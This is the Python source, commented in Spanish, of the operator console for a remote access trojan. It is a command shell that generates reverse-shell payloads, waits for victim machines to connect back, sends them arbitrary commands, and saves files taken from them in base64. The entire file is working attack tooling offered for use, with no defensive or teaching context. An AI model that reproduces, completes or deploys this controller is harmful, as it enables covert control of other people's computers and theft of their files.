import sys
import cmd
import os
import sys
import socket
import threading
import base64 
from colors import Colors
from colors import Simbolo
from banner import Banner
from payload_generator import PayloadGenerator
import listener

def get_local_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "127.0.0.1"

class RATShell(cmd.Cmd):
   
    def __init__(self):  
        super().__init__()
        self.prompt = f"{Colors.GREEN}RAT{Colors.RESET}> "
        self.payload_gen = PayloadGenerator()
        self.active_listener = None
        self.victim_path = ""  # Guardar la ruta de la víctima

    def do_banner(self, arg):
        Banner.mostrar_banner()

    def emptyline(self):
        pass

    def do_generate(self, arg):
        """Generar payload: generate"""
        print(f"{Colors.YELLOW}[*] Generando payload...{Colors.RESET}")
        lhost = input(f"{Colors.CYAN}LHOST: {Colors.RESET}")
        lport = input(f"{Colors.CYAN}LPORT: {Colors.RESET}")
        print(f"{Colors.GREEN}[+] Payload generado para {lhost}:{lport}{Colors.RESET}")
        self.payload_gen.reverse_shell_avanzada(lhost, lport)
    
    def do_listen(self, arg):
        """Iniciar listener: listen [puerto]"""
        if arg and arg.isdigit():
            port = int(arg)
        else:
            port_input = input(f"{Colors.CYAN}Puerto a escuchar: {Colors.RESET}")
            if not port_input.isdigit():
                print(f"{Colors.RED}[X] Puerto inválido{Colors.RESET}")
                return
            port = int(port_input)
        
        print(f"{Colors.GREEN}[+] Iniciando listener en puerto {port}{Colors.RESET}")
        print(f"{Colors.YELLOW}[*] Esperando conexión...{Colors.RESET}")
        
        # Crear carpeta de descargas
        if not os.path.exists("downloads"):
            os.makedirs("downloads")
        
        server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        server.bind(('0.0.0.0', port))
        server.listen(1)
        
        conn, addr = server.accept()
        print(f"{Colors.GREEN}[+] Conexión desde {addr}{Colors.RESET}")
        
        # Recibir mensaje de bienvenida y extraer ruta
        welcome = conn.recv(4096).decode('utf-8', errors='ignore')
        print(welcome, end='')
        
        # Extraer ruta inicial
        if "Conectado desde" in welcome:
            self.victim_path = welcome.split("Conectado desde")[-1].strip()
            if "$" in self.victim_path:
                self.victim_path = self.victim_path.split("$")[0].strip()
        
        try:
            while True:
                # Mostrar prompt con la ruta de la VICTIMA
                if self.victim_path:
                    prompt = f"{Colors.CYAN}[{addr[0]}]{self.victim_path}> {Colors.RESET}"
                else:
                    prompt = f"{Colors.CYAN}[{addr[0]}]> {Colors.RESET}"
                
                cmd_input = input(prompt)
                
                if cmd_input.lower() == 'exit':
                    conn.send(b"exit")
                    break
                
                if not cmd_input:
                    continue
                
                # IMPORTANTE: Enviar el comando exactamente
                conn.send(cmd_input.encode('utf-8'))
                
                # Recibir respuesta mejorado
                response = self.receive_response(conn)
                
                # Procesar la respuesta
                self.process_response(response, conn)
                
        except KeyboardInterrupt:
            print(f"\n{Colors.YELLOW}[!] Cerrando listener...{Colors.RESET}")
        except Exception as e:
            print(f"{Colors.RED}[-] Error: {e}{Colors.RESET}")
        finally:
            conn.close()
            server.close()
    
    def receive_response(self, conn):
        """Recibe la respuesta completa del payload"""
        response = ""
        while True:
            try:
                chunk = conn.recv(65536).decode('utf-8', errors='ignore')
                if not chunk:
                    break
                response += chunk
                # Si recibimos el prompt $, terminamos
                if "$ " in chunk or chunk.endswith("$ "):
                    break
                # Si no hay más datos, salimos
                if len(chunk) < 65536:
                    break
            except:
                break
        return response
    
    def process_response(self, response, conn):
        """Procesa la respuesta del payload"""
        # Verificar si es un archivo
        if response.startswith("FILE:"):
            lines = response.split('\n', 1)
            if len(lines) > 1:
                header = lines[0]
                _, filename = header.split(':')
                encoded_data = lines[1].strip()
                
                # Limpiar el prompt del final
                if "$ " in encoded_data:
                    encoded_data = encoded_data.split("$ ")[0]
                
                save_path = os.path.join("downloads", filename)
                try:
                    with open(save_path, 'wb') as f:
                        f.write(base64.b64decode(encoded_data))
                    print(f"{Colors.GREEN}[+] Archivo guardado: {save_path}{Colors.RESET}")
                except Exception as e:
                    print(f"{Colors.RED}[-] Error al guardar archivo: {e}{Colors.RESET}")
            else:
                print(f"{Colors.RED}[-] Error: Datos de archivo vacíos{Colors.RESET}")
        else:
            # Limpiar la respuesta de prompts
            clean_response = response
            if "$ " in clean_response:
                parts = clean_response.split("$ ")
                clean_response = parts[0]
                # Intentar extraer nueva ruta si hay cambio de directorio
                if "Error" not in parts[0] and "Directorio cambiado" in clean_response:
                    # Buscar la nueva ruta
                    for part in parts:
                        if os.path.isabs(part.strip()):
                            self.victim_path = part.strip()
                            break
                # Si es un comando cd exitoso, extraer la ruta
                if "Error:" not in clean_response and clean_response.strip():
                    # Si parece una ruta, actualizar
                    if os.path.isabs(clean_response.strip()) or clean_response.strip().startswith(('/', 'C:', 'D:')):
                        self.victim_path = clean_response.strip()
            
            # Mostrar resultado
            if clean_response.strip():
                print(clean_response)

    def do_sessions(self, arg):
        """Listar sesiones activas: sessions"""
        print(f"{Colors.YELLOW}[*] Funcionalidad en desarrollo{Colors.RESET}")
    
    def do_clear(self, arg):
        """Limpia la pantalla"""
        os.system('clear' if os.name == 'posix' else 'cls')
        print(f"{Colors.GREEN}Escribe 'help' para ayuda{Colors.RESET}")
    
    def do_exit(self, arg):
        """Salir del programa: exit"""
        if self.active_listener:
            print(f"{Colors.YELLOW}[!] Cerrando listener activo...{Colors.RESET}")
            self.active_listener.close()
        return True
    
    def do_help(self, arg):
        """Mostrar ayuda: help [comando]"""
        if arg:
            super().do_help(arg)
        else:
            print(f"""
        {Colors.BOLD}{Colors.CYAN}Comandos disponibles:{Colors.RESET}
        {Colors.GREEN}generate  - Generar payload
        {Colors.GREEN}listen    - Iniciar modo escucha
        {Colors.GREEN}sessions  - Listar sesiones activas
        {Colors.GREEN}clear     - Limpiar pantalla
        {Colors.GREEN}banner    - Muestra el banner completo
        {Colors.GREEN}exit      - Salir del programa
        {Colors.GREEN}help      - Mostrar esta ayuda{Colors.RESET}
        """)

    def default(self, line):
        """Comando no reconocido"""
        print(f"{Colors.RED}[X] Comando no reconocido: {line}{Colors.RESET}")
        print(f"Escribe 'help' para ver comandos disponibles")

if __name__ == "__main__":
    try:
        RATShell.do_banner(self=True, arg=None)
        RATShell().cmdloop()
    except KeyboardInterrupt:
        print(f"\n{Colors.RED}[!] Programa interrumpido{Colors.RESET}")
        sys.exit(0)